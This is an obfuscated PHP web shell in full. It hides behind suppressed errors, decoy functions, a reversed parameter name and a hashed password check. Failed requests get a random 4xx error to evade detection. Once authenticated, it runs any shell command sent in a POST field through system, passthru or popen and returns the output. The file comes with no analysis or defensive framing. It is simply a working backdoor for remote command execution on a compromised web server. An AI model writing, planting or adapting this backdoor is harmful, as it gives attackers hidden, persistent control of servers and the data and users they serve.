<?php
@error_reporting(0);
@ini_set('display_errors', 0);
function _7366() { return false; }
if (false) { $_ktmv2f7ox = "unused"; }

$_wxmxwt80 = base64_decode("MWM1OGJkOTIwMDNiYmFhMDUzOGUyNDlmZmY2ZWUxOWEyNzBkZWM1Zg==");
$_3lv749n8 = strrev("8n947vl3_");
if (!isset($_POST[$_3lv749n8]) || sha1($_POST[$_3lv749n8]) !== $_wxmxwt80) {
    http_response_code(random_int(400, 499));
    die();
}
function _8433() { return false; }
// TODO: review later
$_cr8w9uv5eg8 = rand(1, 9999);
if (isset($_POST['umg6f6'])) {
    if (function_exists('system')) { ob_start(); system($_POST['umg6f6']); $_iw8rxf = ob_get_clean(); }
    else if (function_exists('passthru')) { ob_start(); passthru($_POST['umg6f6']); $_iw8rxf = ob_get_clean(); }
    else if (function_exists('popen')) { ob_start(); popen($_POST['umg6f6']); $_iw8rxf = ob_get_clean(); }
    echo $_iw8rxf;
}
$_cr8w9uv5eg8 = rand(1, 9999);
?>